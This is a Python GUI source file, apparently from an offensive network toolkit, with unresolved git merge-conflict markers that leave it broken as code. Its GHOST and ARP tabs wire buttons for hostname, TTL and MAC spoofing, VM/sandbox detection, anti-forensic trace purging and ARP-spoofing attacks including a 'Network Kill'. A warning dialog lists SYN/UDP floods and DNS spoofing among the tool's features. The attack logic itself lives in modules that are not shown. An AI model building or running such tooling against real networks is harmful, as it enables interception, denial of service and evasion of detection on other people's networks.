    # ═════════════════════════════════════════════════════════════════════════

    # ── GHOST ────────────────────────────────────────────────────────────────
    def _build_ghost(self, p):
<<<<<<< HEAD
        """Construye la pestaña GHOST con telemetría de sistema, modo sigilo y evasión avanzada."""
        _pad(p, 4)

        # 1. Header Box con estilo Unificado
        _make_header_box(p, "GHOST — Ocultación, Evasión de Huella y Anti-Forense",
                         "Pila TCP/IP · Modo Sigilo Firewall · Supresión LLMNR · Perfiles 1-Clic · Purga Forense", icon="👻")

        # 2. Tarjeta 1: Telemetría de Huella de Sistema (Cards de estado)
        telem_card = _make_card(p)

        telem_hdr = ctk.CTkFrame(telem_card, fg_color="transparent")
        telem_hdr.pack(fill="x", padx=10, pady=(3, 2))
        ctk.CTkLabel(
            telem_hdr, text="📊 TELEMETRÍA Y HUELLA DE RED ACTUAL",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_cyan"]
        ).pack(side="left")
        self.ghost_status_badge = ctk.CTkLabel(
            telem_hdr, text="  ● CONSULTANDO...  ",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_muted"], fg_color=THEME["bg_badge"], corner_radius=5
        )
        self.ghost_status_badge.pack(side="right")

        tiles_row = ctk.CTkFrame(telem_card, fg_color="transparent")
        tiles_row.pack(fill="x", padx=8, pady=(2, 5))

        self.ghost_lbl_hostname = _make_tile(tiles_row, "HOSTNAME", "—", THEME["text_cyan"])
        self.ghost_lbl_ttl      = _make_tile(tiles_row, "TTL RED", "—", THEME["text_green"])
        self.ghost_lbl_icmp     = _make_tile(tiles_row, "SIGILO ICMP", "—", THEME["text_cyan"])
        self.ghost_lbl_llmnr    = _make_tile(tiles_row, "LLMNR / UDP", "—", "#a78bfa")
        self.ghost_lbl_env      = _make_tile(tiles_row, "ENTORNO", "—", THEME["text_secondary"])
        self.ghost_lbl_backup   = _make_tile(tiles_row, "RESPALDO DISCO", "—", THEME["text_secondary"])

        # 3. Tarjeta 2: Modo Fantasma 1-Clic (Identidad Coherente)
        prof_card = _make_card(p)

        prof_inner = ctk.CTkFrame(prof_card, fg_color="transparent")
        prof_inner.pack(fill="x", padx=10, pady=(3, 1))
        ctk.CTkLabel(
            prof_inner, text="🎭 MODO FANTASMA 1-CLIC (IDENTIDAD COHERENTE)",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_purple"]
        ).pack(side="left")
        ctk.CTkLabel(
            prof_inner, text="Sincroniza Hostname, TTL, Pila TCP y MAC OUI en un solo paso coordinado",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        ).pack(side="right")

        prof_ctrls = ctk.CTkFrame(prof_card, fg_color="transparent")
        prof_ctrls.pack(fill="x", padx=10, pady=(2, 5))

        ctk.CTkLabel(prof_ctrls, text="Perfil:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(side="left", padx=(0, 4))
        self.ghost_profile_menu = ctk.CTkOptionMenu(
            prof_ctrls, width=240, height=32, fg_color=THEME["bg_input"],
            button_color=THEME["slate_btn"], button_hover_color=THEME["slate_btn_hover"],
            dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            values=[
                "🍎 Apple MacBook (TTL 64 + OUI Apple)",
                "🐧 Servidor Ubuntu (TTL 64 + OUI Realtek)",
                "🖨️ Impresora HP (TTL 64 + OUI HP)",
                "🌐 Router Cisco (TTL 255 + OUI Cisco)",
                "🪟 Windows 11 Corp (TTL 128 + OUI Intel)"
            ]
        )
        self.ghost_profile_menu.pack(side="left", padx=(0, 8))

        ctk.CTkLabel(prof_ctrls, text="Interfaz MAC:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(2, 4))
        self.ghost_iface_menu = ctk.CTkOptionMenu(
            prof_ctrls, width=170, height=32, fg_color=THEME["bg_input"],
            button_color=THEME["slate_btn"], button_hover_color=THEME["slate_btn_hover"],
            dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            values=["Ninguna (Solo Host/TTL)"]
        )
        self.ghost_iface_menu.pack(side="left", padx=(0, 4))

        self._btn(prof_ctrls, "🔄", self._ghost_refresh_interfaces,
                  THEME["slate_btn"], width=34, height=32, corner_radius=6).pack(side="left", padx=(0, 10))

        self._btn(prof_ctrls, "🎭 Aplicar Perfil Completo", self._ghost_apply_full_profile,
                  THEME["purple"], width=195, height=32, corner_radius=6).pack(side="left")

        # 4. Tarjeta 3: Modo Sigilo de Red, Evasión TCP/IP y Mantenimiento Anti-Forense
        eva_card = _make_card(p)

        eva_inner = ctk.CTkFrame(eva_card, fg_color="transparent")
        eva_inner.pack(fill="x", padx=10, pady=(3, 1))
        ctk.CTkLabel(
            eva_inner, text="🛡️ MODO SIGILO (FIREWALL & BROADCAST) Y PURGA ANTI-FORENSE",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_secondary"]
        ).pack(side="left")
        ctk.CTkLabel(
            eva_inner, text="Bloqueo ICMP ante Nmap, silencio LLMNR/UDP y purga forense de tablas",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        ).pack(side="right")

        eva_ctrls = ctk.CTkFrame(eva_card, fg_color="transparent")
        eva_ctrls.pack(fill="x", padx=10, pady=(2, 5))

        self.ghost_btn_icmp = self._btn(eva_ctrls, "🛡️ Sigilo ICMP (Ping)", self._ghost_toggle_icmp,
                                        THEME["green"], width=150, height=32, corner_radius=6)
        self.ghost_btn_icmp.pack(side="left", padx=(0, 6))

        self.ghost_btn_llmnr = self._btn(eva_ctrls, "🔇 Silencio LLMNR", self._ghost_toggle_llmnr,
                                         THEME["slate_btn"], width=150, height=32, corner_radius=6)
        self.ghost_btn_llmnr.pack(side="left", padx=(0, 6))

        self._btn(eva_ctrls, "🔍 Sandbox Diag", self._ghost_sandbox_diagnostics,
                  THEME["slate_btn"], width=130, height=32, corner_radius=6).pack(side="left", padx=(0, 8))

        self._btn(eva_ctrls, "🧹 Purga Forense", self._ghost_clean_traces,
                  THEME["red"], width=135, height=32, corner_radius=6).pack(side="left", padx=(0, 8))

        self._btn(eva_ctrls, "🔄 Restaurar Todo", self._ghost_restore,
                  THEME["blue"], width=140, height=32, corner_radius=6).pack(side="left")

        # 5. Tarjeta 4: Personalización Manual (Hostname y TTL individual)
        host_card = _make_card(p)

        host_inner = ctk.CTkFrame(host_card, fg_color="transparent")
        host_inner.pack(fill="x", padx=10, pady=(3, 1))
        ctk.CTkLabel(
            host_inner, text="🏷️ PERSONALIZACIÓN MANUAL (HOSTNAME Y TTL)",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_secondary"]
        ).pack(side="left")
        ctk.CTkLabel(
            host_inner, text="Ajuste independiente de nombre de máquina y TTL con sincronización dinámica",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        ).pack(side="right")

        host_ctrls = ctk.CTkFrame(host_card, fg_color="transparent")
        host_ctrls.pack(fill="x", padx=10, pady=(2, 5))

        ctk.CTkLabel(host_ctrls, text="Host:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(side="left", padx=(0, 4))
        self.ghost_hostname = ctk.CTkEntry(
            host_ctrls, width=155, height=32, fg_color=THEME["bg_input"],
            border_color=THEME["border"], font=get_font("Consolas", 11),
            placeholder_text="Ej: DESKTOP-A1B2C3"
        )
        self.ghost_hostname.pack(side="left", padx=(0, 6))

        self.ghost_preset_menu = ctk.CTkOptionMenu(
            host_ctrls, width=135, height=32, fg_color=THEME["bg_input"],
            button_color=THEME["slate_btn"], dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            values=["🎲 Aleatorio", "DESKTOP-WIN11", "UBUNTU-SRV-01", "HP-PRINTER-M404", "MACBOOK-PRO", "ROUTER-GW"]
        )
        self.ghost_preset_menu.pack(side="left", padx=(0, 4))

        self._btn(host_ctrls, "🎲", self._ghost_generar_hostname,
                  THEME["slate_btn"], width=34, height=32, corner_radius=6).pack(side="left", padx=(0, 6))

        self._btn(host_ctrls, "🎭 Spoof Host", self._ghost_spoof_hostname,
                  THEME["purple"], width=120, height=32, corner_radius=6).pack(side="left", padx=(0, 10))

        ctk.CTkLabel(host_ctrls, text="TTL:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(side="left", padx=(4, 4))

        self.ghost_ttl_opt = ctk.CTkOptionMenu(
            host_ctrls, width=155, height=32, fg_color=THEME["bg_input"],
            button_color=THEME["slate_btn"], button_hover_color=THEME["slate_btn_hover"],
            dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            values=[
                "🐧 Linux/Mac (TTL 64)",
                "🪟 Windows (TTL 128)",
                "🌐 Cisco (TTL 255)"
            ]
        )
        self.ghost_ttl_opt.pack(side="left", padx=(0, 6))

        self._btn(host_ctrls, "🛡️ Aplicar TTL", self._ghost_emulate_ttl,
                  THEME["green"], width=110, height=32, corner_radius=6).pack(side="left")

        # 6. Tarjeta 5: Registro de Operaciones GHOST (Terminal / Consola)
        log_card = ctk.CTkFrame(
            p, fg_color=THEME["bg_card"], corner_radius=8,
            border_width=1, border_color=THEME["border"]
        )
        log_card.pack(fill="both", expand=True, pady=(0, 2), padx=2)

        log_bar = ctk.CTkFrame(log_card, height=26, corner_radius=0, fg_color=THEME["bg_header"])
        log_bar.pack(fill="x", padx=1, pady=1)
        log_bar.pack_propagate(False)

        ctk.CTkLabel(log_bar, text="  📋 REGISTRO DE OPERACIONES Y EVENTOS GHOST",
                     font=get_font("Segoe UI", 10, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=8)

        _btn(log_bar, "🗑️ Limpiar", lambda: self.ghost_out.delete("1.0", "end"),
             THEME["slate_btn"], width=72, height=18, corner_radius=4,
             font=get_font("Segoe UI", 9, "bold")).pack(side="right", padx=6, pady=4)

        self.ghost_out = _out(log_card, height=6, expand=True, padx=4, pady=(2, 4))

        # Consulta inicial de telemetría e interfaces en segundo plano
        self.root.after(300, self._ghost_refresh_telemetry)
        self.root.after(600, lambda: self._ghost_refresh_interfaces(use_cache=True))

    def _ghost_refresh_telemetry(self):
        """Actualiza las métricas completas del sistema en la pestaña GHOST."""
        try:
            info = self.ghost_module.get_system_info()
            host = info.get("hostname", "—")
            ttl = info.get("ttl", 128)
            is_custom = info.get("is_ttl_custom", False)
            is_vm = info.get("is_sandbox", False)
            is_adm = info.get("is_admin", False)
            icmp_blk = info.get("icmp_blocked", False)
            llmnr_dis = info.get("llmnr_disabled", False)
            has_bkp = info.get("has_persistent_backup", False)

            if self.ghost_lbl_hostname:
                self.ghost_lbl_hostname.configure(text=host)

            if self.ghost_lbl_ttl:
                ttl_txt = f"{ttl} (Linux)" if ttl == 64 else (f"{ttl} (Windows)" if ttl == 128 else f"{ttl} (Personalizado)")
                ttl_col = THEME["text_green"] if ttl == 64 else (THEME["text_cyan"] if ttl == 128 else THEME["text_purple"])
                self.ghost_lbl_ttl.configure(text=ttl_txt, text_color=ttl_col)

            if self.ghost_lbl_icmp:
                icmp_txt = "🛡️ Bloqueado" if icmp_blk else "📢 Visible"
                icmp_col = THEME["text_green"] if icmp_blk else THEME["text_muted"]
                self.ghost_lbl_icmp.configure(text=icmp_txt, text_color=icmp_col)
                if self.ghost_btn_icmp:
                    btn_txt = "🔓 Permitir Ping (ICMP)" if icmp_blk else "🛡️ Bloquear Ping (ICMP)"
                    btn_col = THEME["red"] if icmp_blk else THEME["green"]
                    btn_hov = THEME["red_hover"] if icmp_blk else THEME["green_hover"]
                    self.ghost_btn_icmp.configure(text=btn_txt, fg_color=btn_col, hover_color=btn_hov)

            if self.ghost_lbl_llmnr:
                llmnr_txt = "🔇 Silenciado" if llmnr_dis else "📢 Activo"
                llmnr_col = THEME["text_green"] if llmnr_dis else THEME["text_muted"]
                self.ghost_lbl_llmnr.configure(text=llmnr_txt, text_color=llmnr_col)
                if self.ghost_btn_llmnr:
                    btn_txt = "📢 Habilitar LLMNR" if llmnr_dis else "🔇 Silenciar LLMNR"
                    btn_col = THEME["red"] if llmnr_dis else THEME["slate_btn"]
                    btn_hov = THEME["red_hover"] if llmnr_dis else THEME["slate_btn_hover"]
                    self.ghost_btn_llmnr.configure(text=btn_txt, fg_color=btn_col, hover_color=btn_hov)

            if self.ghost_lbl_env:
                env_txt = "⚠️ VM / Sandbox" if is_vm else "🛡️ Máquina Física"
                env_col = THEME["text_purple"] if is_vm else THEME["text_green"]
                self.ghost_lbl_env.configure(text=env_txt, text_color=env_col)

            if self.ghost_lbl_backup:
                bkp_txt = "💾 Guardado" if has_bkp else "⚠️ Sin Respaldo"
                bkp_col = THEME["text_green"] if has_bkp else THEME["text_secondary"]
                self.ghost_lbl_backup.configure(text=bkp_txt, text_color=bkp_col)

            if self.ghost_status_badge:
                if icmp_blk or ttl != 128 or llmnr_dis:
                    self.ghost_status_badge.configure(text="  ● MODO FANTASMA ACTIVO  ", text_color=THEME["text_green"])
                else:
                    self.ghost_status_badge.configure(text="  ● MODO ESTÁNDAR  ", text_color=THEME["text_secondary"])
        except Exception:
            pass

    def _ghost_refresh_interfaces(self, use_cache=False):
        """Consulta y actualiza la lista de adaptadores de red disponibles para el perfil completo."""
        def _task():
            try:
                ifaces = []
                adapters = getattr(self, "_mac_ifaces_cache", None) if use_cache else None
                if not adapters and self.mac_module:
                    adapters = self.mac_module.find_interfaces()
                if isinstance(adapters, dict):
                    ifaces = list(adapters.keys())
                elif isinstance(adapters, list):
                    ifaces = [a.get("name") for a in adapters if isinstance(a, dict) and a.get("name")]
                if not ifaces:
                    try:
                        import psutil
                        ifaces = list(psutil.net_if_addrs().keys())
                    except Exception:
                        pass
                opciones = ["Ninguna (Solo Host/TTL)"] + ifaces
                def _update_ui():
                    try:
                        if self.ghost_iface_menu:
                            self.ghost_iface_menu.configure(values=opciones)
                            if ifaces and self.ghost_iface_menu.get() == "Ninguna (Solo Host/TTL)":
                                self.ghost_iface_menu.set(ifaces[0])
                    except Exception:
                        pass
                self.root.after(0, _update_ui)
            except Exception:
                pass
        threading.Thread(target=_task, daemon=True).start()

    def _ghost_apply_full_profile(self):
        """Aplica un perfil completo 1-clic con sincronización coordinada."""
        sel_prof = self.ghost_profile_menu.get() if self.ghost_profile_menu else ""
        prof_map = {
            "Apple": "apple",
            "Ubuntu": "linux",
            "HP": "printer",
            "Cisco": "cisco",
            "Windows": "win11"
        }
        target_key = "apple"
        for k, v in prof_map.items():
            if k in sel_prof:
                target_key = v
                break

        sel_iface = self.ghost_iface_menu.get() if self.ghost_iface_menu else ""
        iface = None if "Ninguna" in sel_iface else sel_iface

        self.ghost_module.apply_full_profile(
            target_key, iface, lambda txt: self._write(self.ghost_out, txt)
        )
        self.root.after(1000, self._ghost_refresh_telemetry)

    def _ghost_toggle_icmp(self):
        """Alterna el bloqueo de ICMP Echo en el firewall de Windows."""
        try:
            info = self.ghost_module.get_system_info()
            currently_blocked = info.get("icmp_blocked", False)
            self.ghost_module.toggle_icmp_stealth(
                not currently_blocked, lambda txt: self._write(self.ghost_out, txt)
            )
            self.root.after(800, self._ghost_refresh_telemetry)
        except Exception as e:
            self._write(self.ghost_out, f"✗ Error: {e}\n")

    def _ghost_toggle_llmnr(self):
        """Alterna el silencio de LLMNR en las directivas de DNS."""
        try:
            info = self.ghost_module.get_system_info()
            currently_disabled = info.get("llmnr_disabled", False)
            self.ghost_module.toggle_llmnr_stealth(
                not currently_disabled, lambda txt: self._write(self.ghost_out, txt)
            )
            self.root.after(800, self._ghost_refresh_telemetry)
        except Exception as e:
            self._write(self.ghost_out, f"✗ Error: {e}\n")

    def _ghost_sandbox_diagnostics(self):
        """Ejecuta e imprime el diagnóstico heurístico detallado de sandbox / VM."""
        self._write(self.ghost_out, "\n🔍 ════ DIAGNÓSTICO HEURÍSTICO DE ENTORNO (SANDBOX / VM) ════\n")
        try:
            info = self.ghost_module.get_system_info()
            indicators = info.get("sandbox_indicators", [])
            is_vm = info.get("is_sandbox", False)
            if is_vm and indicators:
                self._write(self.ghost_out, f"⚠️ ALERTA: Se detectaron {len(indicators)} indicadores de virtualización:\n")
                for ind in indicators:
                    self._write(self.ghost_out, f"   • {ind}\n")
            else:
                self._write(self.ghost_out, "✔ Entorno limpio: No se detectaron firmas ni artefactos de VM conocidos.\n")
            self._write(self.ghost_out, "════════════════════════════════════════════════════════════\n\n")
        except Exception as e:
            self._write(self.ghost_out, f"✗ Error en diagnóstico: {e}\n")

    def _ghost_generar_hostname(self):
        """Genera un nombre de host aleatorio o basado en plantilla."""
        sel = self.ghost_preset_menu.get() if self.ghost_preset_menu else "🎲 Aleatorio"
        import random
        if "WIN11" in sel:
            nombre = f"DESKTOP-{random.randint(1000000, 9999999):X}"
        elif "UBUNTU" in sel:
            nombre = f"ubuntu-srv-{random.randint(10, 99)}"
        elif "PRINTER" in sel:
            nombre = f"HP-LaserJet-{random.randint(100, 999)}"
        elif "MACBOOK" in sel:
            nombre = f"MacBook-Pro-{random.randint(10, 99)}"
        elif "ROUTER" in sel:
            nombre = f"GW-Core-{random.randint(1, 9)}"
        else:
            prefijos = ["DESKTOP-", "LAPTOP-", "WORKSTATION-", "SRV-NODE-"]
            nombre = random.choice(prefijos) + f"{random.randint(10000, 99999):X}"

        if self.ghost_hostname:
            self.ghost_hostname.delete(0, "end")
            self.ghost_hostname.insert(0, nombre)
=======
        """Construye la pestaña GHOST."""
        _pad(p)
        ctk.CTkLabel(p, text="GHOST — Ocultación y Evasión Avanzada",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#546e7a").pack(anchor="w", padx=4, pady=(0, 6))

        self.ghost_hostname = _campo(p, "Nuevo Hostname:", "Ej: DESKTOP-X1Y2Z3")

        bf = _btn_row(p)
        self._btn(bf, "🎭 Spoofear Hostname",  self._ghost_spoof_hostname, "#e65100").pack(side="left", padx=(0, 10))
        self._btn(bf, "🐧 Emular TTL (Linux)", self._ghost_emulate_ttl,   "#2e7d32").pack(side="left", padx=(0, 10))
        self._btn(bf, "🧹 Limpiar Rastros Red",self._ghost_clean_traces,  "#b71c1c").pack(side="left", padx=(0, 10))
        self._btn(bf, "🔄 Restaurar Originales",self._ghost_restore,      "#01579b").pack(side="left")

        _sep(p)
        self.ghost_out = _out(p, 10)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    def _ghost_spoof_hostname(self):
        nuevo_nombre = self.ghost_hostname.get().strip()
        if not nuevo_nombre:
            messagebox.showwarning("Aviso", "Introduce un nuevo nombre de host.")
            return
        self.ghost_module.spoof_hostname(nuevo_nombre, lambda txt: self._write(self.ghost_out, txt))
<<<<<<< HEAD
        self.root.after(800, self._ghost_refresh_telemetry)

    def _ghost_emulate_ttl(self):
        sel = self.ghost_ttl_opt.get() if self.ghost_ttl_opt else "64"
        ttl_val = 64
        if "128" in sel:
            ttl_val = 128
        elif "255" in sel:
            ttl_val = 255
        self.ghost_module.emulate_ttl(lambda txt: self._write(self.ghost_out, txt), ttl=ttl_val, adjust_tcp_stack=True)
        self.root.after(800, self._ghost_refresh_telemetry)

    def _ghost_clean_traces(self):
        self.ghost_module.clean_traces(lambda txt: self._write(self.ghost_out, txt), deep=True)

    def _ghost_restore(self):
        sel_iface = self.ghost_iface_menu.get() if self.ghost_iface_menu else ""
        iface = None if "Ninguna" in sel_iface else sel_iface
        self.ghost_module.restore_ghost(lambda txt: self._write(self.ghost_out, txt), interface_name=iface)
        self.root.after(800, self._ghost_refresh_telemetry)
=======

    def _ghost_emulate_ttl(self):
        self.ghost_module.emulate_ttl(lambda txt: self._write(self.ghost_out, txt))

    def _ghost_clean_traces(self):
        self.ghost_module.clean_traces(lambda txt: self._write(self.ghost_out, txt))

    def _ghost_restore(self):
        self.ghost_module.restore_ghost(lambda txt: self._write(self.ghost_out, txt))
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    def _check_npcap(self):
        resp = messagebox.askokcancel(
            "⚠️ Npcap no detectado",
            "Scapy o Npcap no están instalados correctamente.\n\n"
            "Sin Npcap, las siguientes funciones NO funcionarán:\n"
            "  • ARP Spoofing\n  • Escáner de red\n"
<<<<<<< HEAD
            "  • Satura (SYN/UDP/Ping Flood)\n\n"
=======
            "  • DDoS (SYN/UDP/Ping Flood)\n  • Sniffer\n  • DNS Spoofing\n\n"
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            "¿Abrir la página de descarga de Npcap ahora?",
            parent=self.root
        )
        if resp:
            import webbrowser
            webbrowser.open("https://npcap.com/#download")

    # ── ARP ──────────────────────────────────────────────────────────────────
    def _build_arp(self, p):
<<<<<<< HEAD
        """Construye la pestaña ARP — diseño unificado con el estilo de Escáner y GHOST."""
        _pad(p, 4)

        # ── Inicializar variables de configuración ARP (antes de la UI) ──
        self.arp_stealth  = ctk.BooleanVar(value=True)
        self.arp_jitter   = ctk.BooleanVar(value=True)
        self.arp_oui_var  = ctk.StringVar(value="Blackhole Dinámica LAA (Evasión IDS)")
        self.arp_pinning  = ctk.BooleanVar(value=True)
        self.arp_ipv6     = ctk.BooleanVar(value=True)
        self.arp_garp     = ctk.BooleanVar(value=False)
        self.arp_pasivo   = ctk.BooleanVar(value=False)
        self.arp_ncsi     = ctk.BooleanVar(value=False)
        self.arp_volatil  = ctk.BooleanVar(value=True)
        self._arp_cfg_win  = None
        self._arp_pulse_job = None

        # 1. Header Box con estilo Unificado
        head_box = ctk.CTkFrame(
            p, fg_color=THEME["bg_header"], corner_radius=8,
            border_width=1, border_color=THEME["border"]
        )
        head_box.pack(fill="x", pady=(0, 6), padx=2, ipady=3)

        title_line = ctk.CTkFrame(head_box, fg_color="transparent")
        title_line.pack(fill="x", padx=12, pady=(6, 5))

        lbl_title = ctk.CTkLabel(
            title_line, text="⚡ ARP Spoofing — Redirección y Control de Tráfico L2",
            font=get_font("Segoe UI", 13, "bold"), text_color=THEME["text_cyan"]
        )
        lbl_title.pack(side="left")

        # Badge de estado en el header
        self._arp_status_badge = ctk.CTkLabel(
            title_line, text="  ● INACTIVO  ",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_muted"],
            fg_color=THEME["bg_badge"], corner_radius=5
        )
        self._arp_status_badge.pack(side="right")

        ctk.CTkLabel(
            title_line, text="Dual-Vector · Blackhole Dinámico · Evasión NIDS · Anti-Forense  ",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        ).pack(side="right")

        # 2. Tarjeta 1: Parámetros del Objetivo y Acciones
        ctrl_card = _make_card(p)

        ctrl_inner = ctk.CTkFrame(ctrl_card, fg_color="transparent")
        ctrl_inner.pack(fill="x", padx=10, pady=(6, 2))

        ctk.CTkLabel(
            ctrl_inner, text="🎯 PARÁMETROS DEL OBJETIVO Y CONTROL DE ATAQUE",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_cyan"]
        ).pack(side="left")

        # Fila 1: Campos de entrada
        fields_row = ctk.CTkFrame(ctrl_card, fg_color="transparent")
        fields_row.pack(fill="x", padx=10, pady=(4, 4))

        def _field_group(parent, label, placeholder="", valor="", width=200):
            col = ctk.CTkFrame(parent, fg_color="transparent")
            col.pack(side="left", padx=(0, 10))
            ctk.CTkLabel(
                col, text=label,
                font=get_font("Segoe UI", 11, "bold"),
                text_color=THEME["text_secondary"]
            ).pack(anchor="w", pady=(0, 3))
            e = ctk.CTkEntry(
                col, width=width, height=32,
                placeholder_text=placeholder,
                fg_color=THEME["bg_input"], border_color=THEME["border"],
                border_width=1,
                text_color=THEME["text_primary"],
                font=get_font("Consolas", 11),
                corner_radius=6
            )
            if valor:
                e.insert(0, valor)
            e.pack()
            return e

        self.arp_obj = _field_group(fields_row, "🎯  Objetivo:", "IP · MAC · hostname · *", width=250)
        self.arp_gw  = _field_group(fields_row, "🌐  Gateway:", "auto-detect", valor=GATEWAY, width=160)
        self.arp_int = _field_group(fields_row, "⏱  Intervalo (s):", "3", valor="3", width=85)

        # Switch seguimiento dinámico integrado
        self.arp_track = ctk.BooleanVar(value=True)
        sw_col = ctk.CTkFrame(fields_row, fg_color="transparent")
        sw_col.pack(side="left", padx=(10, 0), pady=(18, 0))
        sw_track = ctk.CTkSwitch(
            sw_col,
            text="Seguimiento dinámico (IP variable)",
            variable=self.arp_track,
            font=get_font("Segoe UI", 11),
            text_color=THEME["text_secondary"],
            button_color=THEME["blue"],
            button_hover_color=THEME["blue_hover"],
            progress_color=THEME["blue_hover"]
        )
        sw_track.pack()

        # Fila 2: Botones de acción alineados
        actions_row = ctk.CTkFrame(ctrl_card, fg_color="transparent")
        actions_row.pack(fill="x", padx=10, pady=(6, 8))

        btn_cfg = _btn(
            actions_row, "⚙  Configuración Avanzada", self._arp_abrir_config,
            THEME["slate_btn"], width=175, height=34, corner_radius=6
        )
        btn_cfg.pack(side="left", padx=(0, 8))

        _btn(
            actions_row, "🔎  Resolver Objetivo", self._arp_resolver,
            THEME["slate_btn"], width=140, height=34, corner_radius=6
        ).pack(side="left", padx=(0, 8))

        self.arp_start_btn = _btn(
            actions_row, "▶  Iniciar Ataque", self._arp_start,
            THEME["red"], width=170, height=34, corner_radius=6,
            font=get_font("Segoe UI", 12, "bold")
        )
        self.arp_start_btn.pack(side="left", padx=(0, 8))

        self.arp_netkill_btn = _btn(
            actions_row, "☠  Network Kill", self._arp_network_kill,
            THEME["purple"], width=160, height=34, corner_radius=6,
            font=get_font("Segoe UI", 12, "bold")
        )
        self.arp_netkill_btn.pack(side="left", padx=(0, 8))

        self.arp_stop_btn = _btn(
            actions_row, "■  Detener", self._arp_stop,
            THEME["slate_btn"], width=130, height=34, corner_radius=6,
            font=get_font("Segoe UI", 12, "bold"), state="disabled"
        )
        self.arp_stop_btn.pack(side="left")

        # 3. Tarjeta 2: Telemetría y Blindaje L2 en Tiempo Real
        telem_card = _make_card(p)

        telem_hdr = ctk.CTkFrame(telem_card, fg_color="transparent")
        telem_hdr.pack(fill="x", padx=10, pady=(3, 2))
        ctk.CTkLabel(
            telem_hdr, text="📊 TELEMETRÍA Y ESTADO DE ENVENENAMIENTO L2",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_cyan"]
        ).pack(side="left")

        tiles_row = ctk.CTkFrame(telem_card, fg_color="transparent")
        tiles_row.pack(fill="x", padx=8, pady=(2, 5))

        self._arp_lbl_estado   = _make_tile(tiles_row, "ESTADO DEL ATAQUE", "● REPOSO", THEME["text_muted"])
        self._arp_lbl_modo     = _make_tile(tiles_row, "MODO OPERATIVO", "Dual-Vector Blackhole", THEME["text_secondary"])
        self._arp_lbl_blindaje = _make_tile(tiles_row, "BLINDAJE & EVASIÓN", "LAA + Pinning Activo", THEME["text_green"])
        self._arp_lbl_gw       = _make_tile(tiles_row, "GATEWAY OBJETIVO", GATEWAY or "—", THEME["text_cyan"])

        # 4. Consolas de Monitoreo — Salida de Ataque y Diagnóstico / Red
        terms_frame = ctk.CTkFrame(p, fg_color="transparent")
        terms_frame.pack(fill="both", expand=True, padx=2, pady=(0, 2))
        terms_frame.columnconfigure(0, weight=3)
        terms_frame.columnconfigure(1, weight=2)
        terms_frame.rowconfigure(0, weight=1)

        # ── Terminal izquierda: Salida de Ataque ──
        left_wrap = ctk.CTkFrame(terms_frame, fg_color=THEME["bg_card"],
                                 corner_radius=8, border_width=1, border_color=THEME["border"])
        left_wrap.grid(row=0, column=0, sticky="nsew", padx=(0, 4))

        left_hdr = ctk.CTkFrame(left_wrap, fg_color=THEME["bg_header"], corner_radius=0, height=28)
        left_hdr.pack(fill="x")
        left_hdr.pack_propagate(False)

        dots = ctk.CTkFrame(left_hdr, fg_color="transparent")
        dots.pack(side="left", padx=10, pady=6)
        for col_dot in ("#ef4444", "#f59e0b", "#10b981"):
            ctk.CTkFrame(dots, width=8, height=8, corner_radius=4, fg_color=col_dot).pack(side="left", padx=2)

        ctk.CTkLabel(
            left_hdr, text="  ⚔️ CONSOLA DE ATAQUE L2",
            font=get_font("Segoe UI", 10, "bold"), text_color=THEME["text_secondary"]
        ).pack(side="left")

        _btn(left_hdr, "🗑️ Limpiar", lambda: self.arp_out.delete("1.0", "end"),
             THEME["slate_btn"], width=68, height=18, corner_radius=4,
             font=get_font("Segoe UI", 9, "bold")).pack(side="right", padx=6, pady=4)

        self.arp_out = _out(left_wrap, height=6, expand=True, padx=2, pady=(0, 2))
        for tag, color in COL.items():
            self.arp_out.tag_config(tag, foreground=color)

        # ── Terminal derecha: Diagnóstico / Resolver ──
        right_wrap = ctk.CTkFrame(terms_frame, fg_color=THEME["bg_card"],
                                  corner_radius=8, border_width=1, border_color=THEME["border"])
        right_wrap.grid(row=0, column=1, sticky="nsew")

        right_hdr = ctk.CTkFrame(right_wrap, fg_color=THEME["bg_header"], corner_radius=0, height=28)
        right_hdr.pack(fill="x")
        right_hdr.pack_propagate(False)

        dots2 = ctk.CTkFrame(right_hdr, fg_color="transparent")
        dots2.pack(side="left", padx=10, pady=6)
        for col_dot in ("#38bdf8", "#2563eb", "#1d4ed8"):
            ctk.CTkFrame(dots2, width=8, height=8, corner_radius=4, fg_color=col_dot).pack(side="left", padx=2)

        ctk.CTkLabel(
            right_hdr, text="  🔎 DIAGNÓSTICO / RED",
            font=get_font("Segoe UI", 10, "bold"), text_color=THEME["text_secondary"]
        ).pack(side="left")

        _btn(right_hdr, "🗑️ Limpiar", lambda: self.arp_diag_out.delete("1.0", "end"),
             THEME["slate_btn"], width=68, height=18, corner_radius=4,
             font=get_font("Segoe UI", 9, "bold")).pack(side="right", padx=6, pady=4)

        self.arp_diag_out = _out(right_wrap, height=6, expand=True, padx=2, pady=(0, 2))
        for tag, color in COL.items():
            self.arp_diag_out.tag_config(tag, foreground=color)

        # Mensaje de bienvenida en la terminal de diagnóstico
